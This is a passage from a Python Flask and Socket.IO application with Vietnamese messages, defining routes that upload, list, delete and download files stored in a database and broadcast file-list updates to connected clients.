            opt.textContent = `${file.filename} (${formatSize(file.filesize)})`;
            optionSelect.appendChild(opt);
            if (keepSelectedId !== null && Number(file.id) === Number(keepSelectedId)) {
                selectedIdx = idx;
            }
        });
        optionSelect.selectedIndex = selectedIdx;
        syncSelectedOption();
    }
</script>

</body>
</html>
"""


@app.route('/', methods=['GET'])
def index_home():
    return render_template_string(PUBLIC_HOME_HTML)


@app.route('/upload/', methods=['GET', 'POST'])
@app.route('/upload', methods=['GET', 'POST'])
def upload_page():
    if request.method == 'GET':
        return render_template_string(UPLOAD_PAGE_HTML)

    try:
        if 'file' in request.files:
            f = request.files['file']
            if not f or not f.filename:
                return jsonify({"error": "Chưa chọn file"}), 400
            raw = f.read()
            files = save_binary_file(f.filename, raw, len(raw))
            socketio.emit('new_file', files)
            return jsonify({"message": "OK", "filename": f.filename}), 201

        data = request.get_json(silent=True) or {}
        filename = data.get('filename', 'file_khong_ten')
        if 'content_b64' in data:
            raw = base64.b64decode(data['content_b64'])
        else:
            raw = (data.get('content') or '').encode('utf-8')
        files = save_binary_file(filename, raw, data.get('filesize'))
        socketio.emit('new_file', files)
        return jsonify({"message": "OK", "filename": filename}), 201
    except Exception as e:
        print("[upload error]:", repr(e), flush=True)
        return jsonify({"error": str(e)}), 500


@app.route('/uploaded/')
@app.route('/uploaded')
def uploaded_list_page():
    return render_template_string(PUBLIC_HOME_HTML)


@app.route('/uploaded/api/files')
@app.route('/api/files')
def api_files():
    return jsonify(get_recent_files())


@app.route('/api/files/<int:file_id>', methods=['DELETE'])
def api_delete_file(file_id):
    try:
        files = delete_binary_file(file_id)
        socketio.emit('new_file', files)
        return jsonify({"message": "DELETED", "files": files}), 200
    except FileNotFoundError as e:
        return jsonify({"error": str(e)}), 404
    except Exception as e:
        print("[delete_file error]:", repr(e), flush=True)
        return jsonify({"error": str(e)}), 500


@app.route('/uploaded/download/<int:file_id>')
@app.route('/download/<int:file_id>')
def download_file(file_id):
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT filename, content FROM txt_files WHERE id = %s", (file_id,))
        row = cursor.fetchone()
        cursor.close()
        conn.close()

        if row:
            filename, raw = row
            return send_file(
                io.BytesIO(bytes(raw)),
                as_attachment=True,
                download_name=filename,
                mimetype='application/octet-stream'
            )
    except Exception as e:
        print("[download_file error]:", repr(e), flush=True)
    return "File không tồn tại", 404


@socketio.on('connect')
def handle_connect():
    emit('load_files', get_recent_files())


@socketio.on('upload_file')
def handle_upload_socket(data):
    filename = data.get('filename', 'file_khong_ten')
    filesize = data.get('filesize')
    try:
        if 'content_b64' in data:
            raw = base64.b64decode(data['content_b64'])
        else:
            raw = (data.get('content') or '').encode('utf-8')
        files = save_binary_file(filename, raw, filesize)
        emit('new_file', files, broadcast=True)
    except Exception as e:
        print("[socket upload error]:", repr(e), flush=True)
        emit('error_msg', {'error': str(e)})


if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    socketio.run(app, host='0.0.0.0', port=port, debug=False)
